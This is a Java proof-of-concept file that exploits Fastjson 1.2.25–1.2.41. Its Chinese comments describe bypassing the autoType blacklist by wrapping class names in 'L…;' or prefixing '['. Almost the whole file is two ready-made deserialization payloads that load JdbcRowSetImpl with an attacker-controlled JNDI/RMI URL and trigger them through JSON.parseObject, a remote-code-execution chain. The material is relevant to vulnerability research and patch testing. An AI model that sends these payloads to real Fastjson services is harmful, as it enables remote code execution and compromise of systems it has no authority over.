package com.nk7.v1241;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;
import com.alibaba.fastjson.parser.ParserConfig;

/**
 * 博客「1.2.25 - 1.2.41 绕过」链
 * 使用 L 和 ; 或者 [ 绕过黑白名单。
 * <p>
 * 运行前确保：ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
 */
public class Fastjson1241BypassPoc {

    public static void main(String[] args) {
        // 需要开启 AutoType
        ParserConfig.getGlobalInstance().setAutoTypeSupport(true);

        String jndiUrl = args.length > 0 ? args[0] : "rmi://127.0.0.1:1099/Exploit";
        
        // 方式一：L 和 ; 包裹
        String payload1 = "{"
                + "\"@type\":\"Lcom.sun.rowset.JdbcRowSetImpl;\","
                + "\"dataSourceName\":\"" + jndiUrl + "\","
                + "\"autoCommit\":true"
                + "}";

        // 方式二：[ 数组包裹
        String payload2 = "{"
                + "\"@type\":\"[com.sun.rowset.JdbcRowSetImpl\"[{"
                + "\"dataSourceName\":\"" + jndiUrl + "\","
                + "\"autoCommit\":true"
                + "}";

        System.out.println("Payload 1 (L;): " + payload1);
        try {
            JSON.parseObject(payload1, Object.class, Feature.SupportNonPublicField);
        } catch (Exception e) {
            System.out.println(e.getMessage());
        }
    }
}